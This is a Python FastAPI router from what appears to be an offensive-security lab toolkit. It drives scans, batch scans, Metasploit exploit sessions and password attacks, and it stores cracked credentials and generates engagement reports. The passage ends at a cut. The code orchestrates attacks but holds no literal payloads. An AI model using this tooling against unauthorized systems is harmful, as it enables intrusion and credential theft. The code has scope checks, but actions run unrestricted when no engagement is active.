# REST endpoints for launching, caching, aborting, exporting and attacking.
import asyncio
import base64
import json
import logging
import socket
import sqlite3
import time
import urllib.parse
import uuid
from collections.abc import AsyncIterator
from contextlib import suppress
from datetime import UTC, datetime
from typing import Any

from fastapi import APIRouter, BackgroundTasks, HTTPException
from fastapi.responses import StreamingResponse
from paths import data_dir
from schemas import (
    ADBloodhoundRequest,
    ADMitm6Request,
    ADResponderRequest,
    AflRunRequest,
    AflRunResult,
    AircrackRequest,
    AircrackResult,
    AttackRequest,
    BatchScanRequest,
    BatchScanResult,
    BisectRequest,
    BisectResult,
    ContainerEscapeResult,
    ContainerFuzzRequest,
    ContainerFuzzResult,
    CorpusAddRequest,
    CorpusDiffRequest,
    CorpusEntry,
    CorpusImportRequest,
    CorpusRetentionRequest,
    CoverageImportRequest,
    CoverageImportResult,
    DBInterrogateRequest,
    DeepAttackRequest,
    DockerGuardRequest,
    DockerGuardResult,
    FfufRequest,
    FfufResult,
    FireTVRequest,
    FireTVResult,
    FuzzProfile,
    FuzzProfileSave,
    FuzzRequest,
    FuzzWorkbenchCatalogResult,
    FuzzWorkbenchDictionaryRequest,
    FuzzWorkbenchDictionaryResult,
    FuzzWorkbenchDigestRequest,
    FuzzWorkbenchEncodeRequest,
    FuzzWorkbenchEncodeResult,
    FuzzWorkbenchJwtRequest,
    FuzzWorkbenchJwtResult,
    FuzzWorkbenchRegexRequest,
    FuzzWorkbenchRegexResult,
    GobusterRequest,
    GobusterResult,
    GraphQLImportRequest,
    GraphQLImportResult,
    GrpcImportRequest,
    GrpcImportResult,
    HarImportRequest,
    HarImportResult,
    Job,
    JohnRequest,
    JohnResult,
    JwtTestRequest,
    JwtTestResult,
    KerberosRoastRequest,
    KerberosRoastResult,
    KubeletAuditRequest,
    KubeletAuditResult,
    LateralRequest,
    NiktoRequest,
    NiktoResult,
    NmapNSERequest,
    NmapNSEResult,
    NucleiRequest,
    NucleiResult,
    OpenApiImportRequest,
    OpenApiImportResult,
    PaginatedJobs,
    PcapSeedRequest,
    PcapSeedResult,
    RateFuzzRequest,
    RateFuzzResult,
    RbacAuditRequest,
    RbacAuditResult,
    Report,
    ScanRequest,
    SessionFuzzRequest,
    SessionFuzzResult,
    ShardFuzzRequest,
    ShardFuzzResult,
    SmbSharesDeltaRequest,
    SmbSharesRequest,
    SmbSharesResult,
    SnmpAuditRequest,
    SnmpAuditResult,
    SpiderRequest,
    SpiderResult,
    SqlmapDumpRequest,
    SqlmapDumpResult,
    SqlmapRequest,
    SqlmapResult,
    SqlmapTamperRequest,
    SsrfProbeRequest,
    SsrfProbeResult,
    StatefulFuzzRequest,
    StatefulFuzzResult,
    TlsFingerprintRequest,
    TlsFingerprintResult,
    TlsInventoryDigestRequest,
    TlsInventoryRequest,
    TlsInventoryResult,
    TsharkRequest,
    TsharkResult,
    VulnLeadsRequest,
    WebSocketFuzzRequest,
    WebSocketFuzzResult,
    WpscanRequest,
    WpscanResult,
    ZapRequest,
    ZapResult,
)
from services.cve_lookup import CveDb
from services.discovery import NeighborFinder
from services.msfrpc import MsfClient
from services.report import build_report
from services.scan_pipeline import ScanPipeline, _ScanAbort

logger = logging.getLogger("h4k.routers.scan")

router = APIRouter(prefix="/api")

# In-memory job + scan-cache stores (single-lab deployment; fine for this project).
JOBS: dict[str, dict[str, Any]] = {}
_scan_cache: dict[str, dict[str, Any]] = {}
CACHE_TTL_SECONDS = 300  # re-serve a matching recent scan within 5 minutes

_neighbors_cache: dict[str, list[dict[str, Any]]] = {}
_neighbor_jobs: dict[str, dict[str, Any]] = {}
_fingerprint_jobs: dict[str, dict[str, Any]] = {}
_passattack_jobs: dict[str, dict[str, Any]] = {}
_attack_cache: dict[str, list[dict[str, Any]]] = {}

# Runtime store lives next to the bundled data on a host checkout, in
# /opt/h4k/data in the container image. The resolution lives in paths.py so
# the API, the engagement store and the tests always agree.
_RUNTIME_DATA = data_dir()
_NEIGHBOR_DB = _RUNTIME_DATA / "neighbors.db"
_NEIGHBOR_DB.parent.mkdir(parents=True, exist_ok=True)


def _neighbor_db() -> sqlite3.Connection:
    conn = sqlite3.connect(_NEIGHBOR_DB, timeout=10)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS discovered_hosts ("
        "  ip          TEXT PRIMARY KEY,"
        "  mac         TEXT,"
        "  vendor      TEXT,"
        "  hostname    TEXT,"
        "  os_guess    TEXT,"
        "  discovered_at TEXT NOT NULL"
        ")"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS discovered_services ("
        "  ip          TEXT NOT NULL,"
        "  port        INTEGER NOT NULL,"
        "  proto       TEXT NOT NULL DEFAULT 'tcp',"
        "  service     TEXT,"
        "  version     TEXT,"
        "  product     TEXT,"
        "  state       TEXT,"
        "  scanned_at  TEXT NOT NULL,"
        "  PRIMARY KEY (ip, port, proto)"
        ")"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS discovered_service_vulns ("
        "  ip          TEXT NOT NULL,"
        "  port        INTEGER NOT NULL,"
        "  proto       TEXT NOT NULL DEFAULT 'tcp',"
        "  kind        TEXT NOT NULL,"  # 'cve' or 'lead'
        "  vid         TEXT NOT NULL,"  # CVE id, or lead product@version
        "  severity    REAL,"
        "  detail      TEXT,"
        "  found_at    TEXT NOT NULL,"
        "  PRIMARY KEY (ip, port, proto, kind, vid)"
        ")"
    )
    # auxiliary/post matches are recon leads, not exploitable findings
    conn.execute(
        "DELETE FROM discovered_service_vulns WHERE kind='cve' AND detail LIKE '%msf: auxiliary/%'"
    )
    conn.execute(
        "DELETE FROM discovered_service_vulns WHERE kind='cve' AND detail LIKE '%msf: post/%'"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS session_meta ("
        "  key   TEXT PRIMARY KEY,"
        "  value TEXT NOT NULL"
        ")"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS exploit_sessions ("
        "  msf_session_id TEXT PRIMARY KEY,"
        "  host           TEXT NOT NULL,"
        "  port           INTEGER,"
        "  module         TEXT,"
        "  opened_at      TEXT NOT NULL"
        ")"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS found_creds ("
        "  host        TEXT NOT NULL,"
        "  port        INTEGER NOT NULL,"
        "  service     TEXT NOT NULL,"
        "  user        TEXT NOT NULL,"
        "  password    TEXT NOT NULL,"
        "  found_at    TEXT NOT NULL,"
        "  PRIMARY KEY (host, port, service, user, password)"
        ")"
    )
    conn.commit()
    return conn


def _save_neighbor_host(
    ip: str,
    mac: str | None,
    vendor: str | None,
    hostname: str | None,
    os_guess: str | None = None,
) -> None:
    from datetime import UTC, datetime

    if os_guess is None:
        os_guess = _vendor_to_os(vendor) if vendor else None

    conn = _neighbor_db()
    conn.execute(
        "INSERT OR REPLACE INTO discovered_hosts (ip, mac, vendor, hostname, os_guess, discovered_at) "
        "VALUES (?, ?, ?, ?, ?, ?)",
        (ip, mac, vendor, hostname, os_guess, datetime.now(UTC).isoformat()),
    )
    conn.commit()
    conn.close()
    # mirror into the active engagement's asset graph (scope-checked there)
    _eng_ingest_asset(ip, os_=os_guess, vendor=vendor)


def _save_neighbor_services(
    ip: str, services: list[dict[str, Any]], *, complete: bool = False
) -> None:
    """Persist services for a host.

    Partial sweeps (common ports, auto-scan, recheck) must merge: deleting by
    IP would erase open ports found by an earlier full-port fingerprint.
    Only a complete sweep may replace the whole row set.
    """
    from datetime import UTC, datetime

    conn = _neighbor_db()
    if complete:
        conn.execute("DELETE FROM discovered_services WHERE ip = ?", (ip,))
    now = datetime.now(UTC).isoformat()
    # Closed/filtered ports are not services. Persisting them polluted the
    # asset graph and produced "try default credentials" next moves for ports
    # that are not even listening.
    for svc in services:
        if str(svc.get("state") or "open").lower() != "open":
            continue
        conn.execute(
            "INSERT OR REPLACE INTO discovered_services (ip, port, proto, service, version, product, state, scanned_at) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                ip,
                svc.get("port"),
                svc.get("proto", "tcp"),
                svc.get("service"),
                svc.get("version"),
                svc.get("product"),
                svc.get("state"),
                now,
            ),
        )
    conn.commit()
    for svc in services:
        # mirror into the active engagement's asset graph (scope-checked there)
        _eng_ingest_service(ip, svc)


def _load_neighbor_services() -> dict[str, list[dict[str, Any]]]:
    conn = _neighbor_db()
    rows = conn.execute(
        "SELECT ip, port, proto, service, version, product, state FROM discovered_services"
    ).fetchall()
    conn.close()
    out: dict[str, list[dict[str, Any]]] = {}
    for r in rows:
        entry = {
            "port": r[1],
            "proto": r[2],
            "service": r[3],
            "version": r[4],
            "product": r[5],
            "state": r[6],
        }
        out.setdefault(r[0], []).append(entry)
    return out


def _save_service_vulns(
    ip: str, port: int, proto: str, rows: list[dict[str, Any]]
) -> None:
    from datetime import UTC, datetime

    for v in rows:
        # mirror into the active engagement's asset graph (scope-checked there)
        _eng_ingest_vuln(ip, v)
    conn = _neighbor_db()
    now = datetime.now(UTC).isoformat()
    for v in rows:
        conn.execute(
            "INSERT OR REPLACE INTO discovered_service_vulns "
            "(ip, port, proto, kind, vid, severity, detail, found_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            (
                ip,
                port,
                proto,
                v.get("kind", "cve"),
                v.get("vid", ""),
                v.get("severity"),
                v.get("detail"),
                now,
            ),
        )
    conn.commit()


def _load_neighbor_vulns() -> list[dict[str, Any]]:
    conn = _neighbor_db()
    rows = conn.execute(
        "SELECT ip, port, proto, kind, vid, severity, detail FROM discovered_service_vulns ORDER BY severity DESC"
    ).fetchall()
    conn.close()
    return [
        {
            "ip": r[0],
            "port": r[1],
            "proto": r[2],
            "kind": r[3],
            "vid": r[4],
            "severity": r[5],
            "detail": r[6],
        }
        for r in rows
    ]


def passattack_creds() -> dict[str, Any]:
    """All creds found by password attacks (module-level alias of the endpoint)."""
    conn = _neighbor_db()
    rows = conn.execute(
        "SELECT host, port, service, user, password, found_at FROM found_creds ORDER BY found_at DESC"
    ).fetchall()
    conn.close()
    return {
        "creds": [
            {
                "host": r[0],
                "port": r[1],
                "service": r[2],
                "user": r[3],
                "password": r[4],
            }
            for r in rows
        ],
        "count": len(rows),
    }


# ---- session lifecycle -----------------------------------------------------
# A session brackets a body of recon work: everything discovered, fingerprinted
# and correlated lives in the neighbors/graph DB until the operator resets.
# Reset is explicit (a UI button) — never automatic — because the accumulated
# picture IS the deliverable of a lab engagement.


def _new_session_id() -> str:
    return uuid.uuid4().hex[:12]


# ---- engagement scope enforcement ------------------------------------------
# Aggressive actions (password attack, exploit, web probe) must fall inside the
# active engagement's declared CIDRs. Read-only recon (ARP sweep, fingerprint)
# still runs anywhere but out-of-scope results are *not recorded*, so the
# accumulated picture can never grow outside the operator's authorization.


def _eng_active() -> tuple[str | None, Any]:
    """(engagement_id, store) — (None, None) when nothing is scoped."""
    eng_id, store = _active_scope()
    if eng_id is None or store is None:
        return None, None
    return eng_id, store


def _eng_ingest_asset(
    ip: str, os_: str | None = None, vendor: str | None = None
) -> None:
    eng_id, store = _eng_active()
    if not eng_id:
        return
    with suppress(Exception):
        store.upsert_asset(eng_id, str(ip), os=os_, vendor=vendor)


def _eng_ingest_service(ip: str, svc: dict[str, Any]) -> None:
    eng_id, store = _eng_active()
    if not eng_id:
        return
    with suppress(Exception):
        store.upsert_service(eng_id, str(ip), svc)


def _eng_ingest_vuln(ip: str, vuln: dict[str, Any]) -> None:
    eng_id, store = _eng_active()
    if not eng_id:
        return
    with suppress(Exception):
        store.record_vuln(
            eng_id,
            str(ip),
            {
                "name": vuln.get("vid") or "unknown",
                "severity": vuln.get("severity"),
                "module": (
                    (vuln.get("detail") or "").split("msf: ")[-1].split()[0]
                    if "msf: " in (vuln.get("detail") or "")
                    else None
                ),
            },
        )


def _eng_ingest_cred(cred: dict[str, Any], verified: bool = False) -> None:
    eng_id, store = _eng_active()
    if not eng_id:
        return
    with suppress(Exception):
        store.record_credential(
            eng_id,
            cred.get("user") or "",
            cred.get("password") or "",
            service=cred.get("service"),
            origin_host=cred.get("host"),
            origin_port=cred.get("port"),
            verified=verified,
        )


def _active_scope() -> tuple[str | None, Any | None]:
    """(engagement_id, store) for the active engagement, or (None, None)."""
    try:
        import app_state
    except Exception:  # pragma: no cover - tests run flat-loaded
        return None, None
    eng_id = getattr(app_state, "active_engagement_id", None)
    if not eng_id:
        # persisted choice from a previous run (survives container restarts)
        with suppress(Exception):
            conn = _neighbor_db()
            saved = dict(
                conn.execute(
                    "SELECT key, value FROM session_meta WHERE key = 'active_engagement_id'"
                ).fetchall()
            ).get("active_engagement_id")
            conn.close()
            if saved:
                eng_id = str(saved)
                app_state.active_engagement_id = eng_id
    if not eng_id:
        return None, None
    try:
        from services.engagement import EngagementStore

        store = EngagementStore()
        # stale id (engagement deleted) clears itself
        if not any(e["id"] == eng_id for e in store.list_engagements()):
            app_state.active_engagement_id = None
            return None, None
        return eng_id, store
    except Exception:
        return None, None


def _host_in_scope(ip: str) -> tuple[bool, str]:
    """(allowed, reason). No active engagement = allowed (read-only posture)."""
    eng_id, store = _active_scope()
    if eng_id is None or store is None:
        return True, ""
    if store.in_scope(eng_id, str(ip)):
        return True, ""
    return False, f"{ip} is outside the active engagement's authorized scope"


def _demand_scope(ip: str) -> None:
    ok, reason = _host_in_scope(ip)
    if not ok:
        raise HTTPException(status_code=403, detail=reason)


@router.post("/session/scope")
def set_session_scope(req: dict[str, Any]) -> dict[str, Any]:
    """Activate/deactivate the engagement whose CIDRs constrain actions."""
    import app_state

    eng_id = req.get("engagement_id")
    if eng_id:
        from services.engagement import EngagementStore

        store = EngagementStore()
        engs = store.list_engagements()
        if not any(e["id"] == eng_id for e in engs):
            raise HTTPException(status_code=404, detail="engagement not found")
        app_state.active_engagement_id = eng_id
        with suppress(Exception):
            conn = _neighbor_db()
            conn.execute(
                "INSERT OR REPLACE INTO session_meta (key, value) "
                "VALUES ('active_engagement_id', ?)",
                (eng_id,),
            )
            conn.commit()
            conn.close()
        logger.warning(
            "[scope] engaged: %s (%s) -> %s",
            next(e["name"] for e in engs if e["id"] == eng_id),
            eng_id,
            ", ".join(store.scope_of(eng_id)),
        )
        scope = store.scope_of(eng_id)
        name = next(e["name"] for e in engs if e["id"] == eng_id)
        return {
            "status": "scoped",
            "engagement_id": eng_id,
            "name": name,
            "scope": scope,
        }
    app_state.active_engagement_id = None
    # clear the persisted choice too, or a restart would silently re-arm it
    with suppress(Exception):
        conn = _neighbor_db()
        conn.execute("DELETE FROM session_meta WHERE key = 'active_engagement_id'")
        conn.commit()
        conn.close()
    logger.warning("[scope] cleared - actions unrestricted")
    return {"status": "unscoped"}


def _session_scope_info() -> dict[str, Any]:
    eng_id, store = _active_scope()
    if eng_id is None or store is None:
        return {"engagement_id": None, "name": None, "scope": []}
    cidrs = store.scope_of(eng_id)
    engs = store.list_engagements()
    name = next((e["name"] for e in engs if e["id"] == eng_id), eng_id)
    return {"engagement_id": eng_id, "name": name, "scope": cidrs}


def _ensure_session_row() -> dict[str, str]:
    from datetime import UTC, datetime

    conn = _neighbor_db()
    row = dict(conn.execute("SELECT key, value FROM session_meta").fetchall() or [])
    if "session_id" not in row:
        sid = _new_session_id()
        now = datetime.now(UTC).isoformat()
        conn.execute(
            "INSERT OR REPLACE INTO session_meta (key, value) VALUES ('session_id', ?), "
            "('started_at', ?)",
            (sid, now),
        )
        conn.commit()
        conn.close()
        return {"session_id": sid, "started_at": now}
    conn.close()
    return {"session_id": row["session_id"], "started_at": row.get("started_at", "")}


@router.get("/session")
def get_session() -> dict[str, Any]:
    """Current recon session: id, start time, asset counts, active scope."""
    meta = _ensure_session_row()
    conn = _neighbor_db()
    counts = {
        "hosts": conn.execute("SELECT COUNT(*) FROM discovered_hosts").fetchone()[0],
        "services": conn.execute("SELECT COUNT(*) FROM discovered_services").fetchone()[
            0
        ],
        "vulns": conn.execute(
            "SELECT COUNT(*) FROM discovered_service_vulns"
        ).fetchone()[0],
    }
    conn.close()
    return {**meta, **counts, "scope": _session_scope_info()}


@router.get("/session/report")
def session_report(fmt: str = "json") -> Any:
    """Full session writeup: hosts, services, vulns, creds, sessions, attacks.

    Markdown for the disclosure writeup, JSON for further processing,
    PDF for the one-click client handoff.
    """
    meta = _ensure_session_row()
    conn = _neighbor_db()

    hosts = [
        {"ip": r[0], "mac": r[1], "vendor": r[2], "hostname": r[3], "os": r[4]}
        for r in conn.execute(
            "SELECT ip, mac, vendor, hostname, os_guess FROM discovered_hosts ORDER BY ip"
        )
    ]
    svcs = conn.execute(
        "SELECT ip, port, proto, service, product, version, state FROM discovered_services ORDER BY ip, port"
    ).fetchall()
    vulns = [
        {
            "ip": r[0],
            "port": r[1],
            "proto": r[2],
            "kind": r[3],
            "vid": r[4],
            "severity": r[5],
            "detail": r[6],
        }
        for r in conn.execute(
            "SELECT ip, port, proto, kind, vid, severity, detail "
            "FROM discovered_service_vulns ORDER BY severity DESC"
        )
    ]
    creds = [
        {
            "host": r[0],
            "port": r[1],
            "service": r[2],
            "user": r[3],
            "password": r[4],
            "found_at": r[5],
        }
        for r in conn.execute(
            "SELECT host, port, service, user, password, found_at FROM found_creds ORDER BY found_at"
        )
    ]
    sessions = [
        {
            "msf_session_id": r[0],
            "host": r[1],
            "port": r[2],
            "module": r[3],
            "opened_at": r[4],
        }
        for r in conn.execute(
            "SELECT msf_session_id, host, port, module, opened_at FROM exploit_sessions ORDER BY opened_at"
        )
    ]
    attempts: list[dict[str, Any]] = []
    for job in _attack_jobs.values():
        for a in job.get("attacks", []) or []:
            attempts.append(
                {
                    "job": job.get("id"),
                    "host": a.get("host"),
                    "module": a.get("module"),
                    "result": a.get("result"),
                    "detail": (a.get("detail") or "")[:120],
                    "session_id": a.get("session_id"),
                }
            )
    conn.close()

    runs: list[dict[str, Any]] = []
    with suppress(Exception):
        conn = _neighbor_db()
        rows = conn.execute(
            "SELECT run_id, created_at, scope, message, log FROM autopilot_runs ORDER BY created_at DESC LIMIT 5"
        ).fetchall()
        conn.close()
        runs = [
            {
                "run_id": r[0],
                "created_at": r[1],
                "scope": r[2],
                "message": r[3],
                "log": r[4],
            }
            for r in rows
        ]
    recon_bysess: dict[str, list[dict[str, Any]]] = {}
    with suppress(Exception):
        conn = _neighbor_db()
        recon_rows = conn.execute(
            "SELECT msf_session_id, command, output FROM session_recon ORDER BY at"
        ).fetchall()
        conn.close()
        for r in recon_rows:
            recon_bysess.setdefault(str(r[0]), []).append(
                {"command": r[1], "output": str(r[2])[:600]}
            )

    scope = _session_scope_info()
    watch_changes: list[dict[str, Any]] = []
    handoff: list[dict[str, Any]] = []
    if scope.get("engagement_id"):
        with suppress(Exception):
            from services.engagement import EngagementStore

            watch_changes = EngagementStore().watch_changes(
                scope["engagement_id"], limit=10
            )
        with suppress(Exception):
            from services.attck import enrich_engagement
            from services.engagement import EngagementStore as _ES2

            _enr = enrich_engagement(_ES2(), scope["engagement_id"])
            handoff = [
                {"id": t.get("id"), "name": t.get("name"), "count": t.get("count", 0)}
                for t in _enr.get("techniques", [])
            ]
    report = {
        **meta,
        "scope": scope,
        "generated": datetime.now(UTC).isoformat(),
        "hosts": hosts,
        "services": [
            {
                "ip": s[0],
                "port": s[1],
                "proto": s[2],
                "service": s[3],
                "product": s[4],
                "version": s[5],
                "state": s[6],
            }
            for s in svcs
        ],
        "vulns": vulns,
        "credentials": creds,
        "sessions": [
            {**s, "recon": recon_bysess.get(str(s["msf_session_id"]), [])}
            for s in sessions
        ],
        "exploit_attempts": attempts,
        "autopilot_runs": runs,
        "watch_changes": watch_changes,
        "handoff_techniques": handoff,
    }

    scope_info: Any = report["scope"]
    service_rows: Any = report["services"]

    if fmt == "md":
        lines = [
            f"# h4k session report — {meta['session_id']}",
            f"*generated {report['generated']}*",
            "",
        ]
        if scope_info.get("engagement_id"):
            lines.append(
                f"**Scope:** {scope_info.get('name')} — {', '.join(scope_info.get('scope') or [])}"
            )
            lines.append("")
        lines.append("## Hosts discovered")
        for h in hosts:
            lines.append(
                f"- `{h['ip']}` {h['vendor'] or ''} {h['hostname'] or ''} {h['os'] or ''}".rstrip()
            )
        lines.append("")
        lines.append("## Open services")
        lines.append("| Host | Port | Service | Product | Version |")
        lines.append("|---|---|---|---|---|")
        for s in service_rows:
            lines.append(
                f"| `{s['ip']}` | {s['port']} | {s['service'] or '?'} | {s['product'] or ''} | {s['version'] or ''} |"
            )
        lines.append("")
        lines.append("## Likely vulnerable")
        for v in vulns:
            lines.append(f"- **{v['vid']}** on `{v['ip']}:{v['port']}` — {v['detail']}")
        lines.append("")
        lines.append("## Credentials verified")
        lines += [
            f"- `{c['host']}:{c['port']}` {c['service']} — {c['user']}:{c['password']}"
            for c in creds
        ] or ["- none"]
        lines.append("")
        lines.append("## Sessions opened")
        lines += [
            f"- 💀 `{s['host']}` via {s['module']} (session {s['msf_session_id']})"
            for s in sessions
        ] or ["- none"]
        lines.append("")
        lines.append("## Exploit attempts")
        lines += [
            f"- `{a['host']}` {a['module']} → {a['result']}" for a in attempts
        ] or ["- none"]
        lines.append("")
        lines.append("## Lab watch (estate changes)")
        if watch_changes:
            for ch in watch_changes:
                lines.append(f"- {ch['created_at']} [{ch['source']}] {ch['summary']}")
        else:
            lines.append("- no changes recorded yet — run a scan or wait for auto-scan")
        lines.append("")
        lines.append("## Blue-team handoff")
        if handoff:
            for t in handoff:
                lines.append(
                    f"- **{t['id']}** {t.get('name') or ''} (×{t.get('count', 0)})"
                )
            lines.append(
                f"- Navigator layer + Sigma bundle: GET /api/engagement/{scope.get('engagement_id')}/handoff/navigator|sigma"
            )
        else:
            lines.append(
                "- no techniques observed yet — scan and ingest findings first"
            )
        lines.append("")
        try:
            from services.findings import FindingStore

            lines.append(
                FindingStore().report_section(scope.get("engagement_id") or "")
            )
        except Exception:  # pragma: no cover - reporting must never fail
            lines.append("## Finding ledger\n\nunavailable in this build\n")
        if scope.get("engagement_id"):
            try:
                from services.attack_plan import AttackPathService

                lines.append(AttackPathService().report_section(scope["engagement_id"]))
            except Exception:  # pragma: no cover - reporting must never fail
                lines.append(
                    "## Attack paths & coverage\n\nunavailable in this build\n"
                )
        lines.append("")
        lines.append(
            "> Generated for authorized lab use — verify every target was owned before citing it."
        )
        return {"fmt": "md", "content": "\n".join(lines)}
    if fmt == "pdf":
        from fastapi.responses import Response
        from services.pdf_report import build_session_pdf

        try:
            pdf = build_session_pdf(report)
        except RuntimeError as exc:
            raise HTTPException(status_code=500, detail=str(exc)) from exc
        return Response(
            content=pdf,
            media_type="application/pdf",
            headers={"Content-Disposition": "attachment; filename=h4k-session.pdf"},
        )
    return {"fmt": "json", "report": report}


@router.post("/session/reset")
def reset_session(wipe_engagements: bool = False) -> dict[str, Any]:
    """Start a fresh session: wipe discovered hosts/services/vulns, job history
    and caches. Optionally also delete persistent engagements (default: keep).
    """
    from datetime import UTC, datetime

    sid = _ensure_session_row()["session_id"]

    conn = _neighbor_db()
    for table in (
        "discovered_services",
        "discovered_service_vulns",
        "discovered_hosts",
        "found_creds",
        "exploit_sessions",
        "session_recon",
        "autopilot_runs",
    ):
        conn.execute(f"DROP TABLE IF EXISTS {table}")
    new_id = _new_session_id()
    conn.execute(
        "INSERT OR REPLACE INTO session_meta (key, value) VALUES ('session_id', ?), "
        "('started_at', ?)",
        (new_id, datetime.now(UTC).isoformat()),
    )
    # a new session starts unscoped: authorization is per-engagement
    conn.execute("DELETE FROM session_meta WHERE key = 'active_engagement_id'")
    try:
        import app_state

        app_state.active_engagement_id = None
    except Exception:
        pass
    conn.commit()
    conn.close()

    _neighbors_cache.clear()
    _neighbor_jobs.clear()
    _fingerprint_jobs.clear()
    JOBS.clear()
    _scan_cache.clear()
    _attack_cache.clear()
    _attack_jobs.clear()
    _toolkit_jobs.clear()
    _fuzz_jobs.clear()

    engagements_deleted = 0
    if wipe_engagements:
        try:
            from services.engagement import EngagementStore

            store = EngagementStore()
            for eng in store.list_engagements():
                if store.delete_engagement(eng["id"]):
                    engagements_deleted += 1
        except Exception as exc:
            logger.warning("engagement wipe failed: %s", exc)

    logger.info(
        "session reset: %s -> %s (engagements wiped: %d)",
        sid,
        new_id,
        engagements_deleted,
    )
    return {
        "status": "reset",
        "previous_session_id": sid,
        "session_id": new_id,
        "engagements_deleted": engagements_deleted,
    }


def _load_neighbor_hosts() -> dict[str, dict[str, Any]]:
    conn = _neighbor_db()
    rows = conn.execute(
        "SELECT ip, mac, vendor, hostname, os_guess FROM discovered_hosts"
    ).fetchall()
    conn.close()
    return {
        r[0]: {"ip": r[0], "mac": r[1], "vendor": r[2], "hostname": r[3], "os": r[4]}
        for r in rows
    }


_attack_jobs: dict[str, dict[str, Any]] = {}


def _get_msf() -> MsfClient | None:
    from app_state import msf_client

    return msf_client


def _get_cve_db() -> CveDb | None:
    with suppress(Exception):
        from app_state import cve_db

        return cve_db
    return None


def _cache_key(req: ScanRequest) -> str:
    # depth MUST be part of the key: a cached top-1000 result must never be
    # served to a caller who asked for a full 1-65535 sweep.
    depth = getattr(req, "depth", None)
    return (
        f"{req.mode.value}::{req.target}::"
        f"depth={depth.value if depth else 'standard'}::"
        f"creds={int(req.try_default_creds)}::"
        f"attack={int(req.do_attack)}"
    )


def _pull_cached(req: ScanRequest) -> dict[str, Any] | None:
    key = _cache_key(req)
    entry = _scan_cache.get(key)
    if not entry:
        return None
    created = entry.get("created")
    if created and (time.time() - created) < CACHE_TTL_SECONDS:
        return entry
    _scan_cache.pop(key, None)
    return None


def _run_scan(job: dict[str, Any], req: ScanRequest) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", message="scan starting")
    msf = _get_msf()
    if msf is None:
        _update(
            job,
            status="error",
            error="msfrpcd client unavailable",
            message="scan failed",
        )
        return
    report_model: Report | None = None  # noqa: F841

    def _log(msg: str) -> None:
        job.setdefault("log", []).append(msg)
        _update(job, log=job["log"])

    def _stop() -> bool:
        return job.get("status") == "abort_requested"

    pipeline = ScanPipeline(
        msf,
        progress=lambda msg, pct: _update(job, message=msg, progress=pct),
        log=_log,
        should_stop=_stop,
    )
    try:
        raw = pipeline.run(req)
        report = build_report(
            target=req.target,
            mode=req.mode.value,
            hosts=raw.get("hosts", []),
            vulns=raw.get("vulns", []),
            notes=raw.get("notes", []),
            cve_db=_get_cve_db(),
            fingerprints=raw.get("fingerprints", []),
            credentials=raw.get("credentials", []),
            attacks=raw.get("attacks", []),
            security=raw.get("security", []),
            log=job.get("log", []),
            coverage=raw.get("coverage"),
        )
        _scan_cache[_cache_key(req)] = {
            "created": time.time(),
            "report": report.model_dump(),
        }
        # remember verified creds for later opt-in attacks on this target
        _attack_cache[req.target] = raw.get("credentials", [])
        _update(
            job, status="done", progress=100.0, report=report, message="scan complete"
        )
    except _ScanAbort:
        _log("scan aborted")
        _update(
            job, status="aborted", message="scan aborted by operator", progress=100.0
        )
    except Exception as exc:
        logger.exception("scan failed")
        _update(job, status="error", error=str(exc), message="scan failed")


def _update(job: dict[str, Any], **kwargs: Any) -> None:
    old_status = job.get("status")
    job.update(kwargs)
    job["updated"] = datetime.now(UTC).isoformat()
    new_status = job.get("status")
    if "status" in kwargs and new_status != old_status:
        logger.info(
            "[job %s] %s: %s -> %s (%s)",
            job.get("id"),
            job.get("kind", "job"),
            old_status,
            new_status,
            str(job.get("message") or "")[:120],
        )


@router.post("/scan", response_model=Job)
def create_scan(req: ScanRequest, background: BackgroundTasks) -> Job:
    # Serve from cache if we scanned the same target+mode recently.
    cached = _pull_cached(req)
    if cached:
        report = Report(**cached["report"])
        cached_job: dict[str, Any] = {
            "id": uuid.uuid4().hex[:12],
            "target": req.target,
            "status": "done",
            "progress": 100.0,
            "message": "served from cache",
            "report": report,
            "error": None,
            "cached": True,
            "created": datetime.now(UTC).isoformat(),
            "log": ["served from recent scan cache"],
        }
        JOBS[cached_job["id"]] = cached_job
        return Job(**cached_job)

    job: dict[str, Any] = {
        "id": uuid.uuid4().hex[:12],
        # the monitor lists jobs by target, and the report is null until the
        # run finishes, so the target has to live on the job itself
        "target": req.target,
        "status": "queued",
        "progress": 0.0,
        "message": "queued",
        "report": None,
        "error": None,
        "cached": False,
        "created": datetime.now(UTC).isoformat(),
        "log": [],
    }
    job_id = job["id"]
    JOBS[job_id] = job
    background.add_task(_run_scan, job, req)
    logger.info("scan job %s started for %s (%s)", job_id, req.target, req.mode)
    return Job(**job)


@router.post("/scan/batch", response_model=BatchScanResult)
def batch_scan(req: BatchScanRequest, background: BackgroundTasks) -> BatchScanResult:
    """Launch scans against up to 50 targets in a single call.

    Each target gets its own job. Jobs are tracked independently and can be
    monitored via GET /api/jobs or GET /api/jobs/{id}/stream.
    """
    if len(req.targets) > 50:
        raise HTTPException(status_code=422, detail="max 50 targets per batch")
    if not req.targets:
        raise HTTPException(status_code=422, detail="at least one target required")

    import uuid as uuid_mod

    jobs: list[Job] = []
    for target in req.targets:
        job = {
            "id": uuid_mod.uuid4().hex[:12],
            "target": target,
            "status": "queued",
            "progress": 0.0,
            "message": "queued",
            "report": None,
            "error": None,
            "cached": False,
            "created": datetime.now(UTC).isoformat(),
            "log": [],
        }
        JOBS[job["id"]] = job
        req_for_target = ScanRequest(
            target=target,
            mode=req.mode,
            depth=req.depth,
            do_dns_recon=req.do_dns_recon,
            do_vuln_scan=req.do_vuln_scan,
            try_default_creds=req.try_default_creds,
            open_sessions=req.open_sessions,
            do_attack=req.do_attack,
        )
        background.add_task(_run_scan, job, req_for_target)
        jobs.append(Job(**job))

    batch_id = uuid_mod.uuid4().hex[:12]
    logger.info("batch scan %s launched with %d targets", batch_id, len(jobs))
    return BatchScanResult(
        batch_id=batch_id,
        jobs=jobs,
        launched=len(jobs),
        message=f"Launched {len(jobs)} scans. Monitor at GET /api/jobs",
    )


@router.post("/scan/{job_id}/abort", response_model=Job)
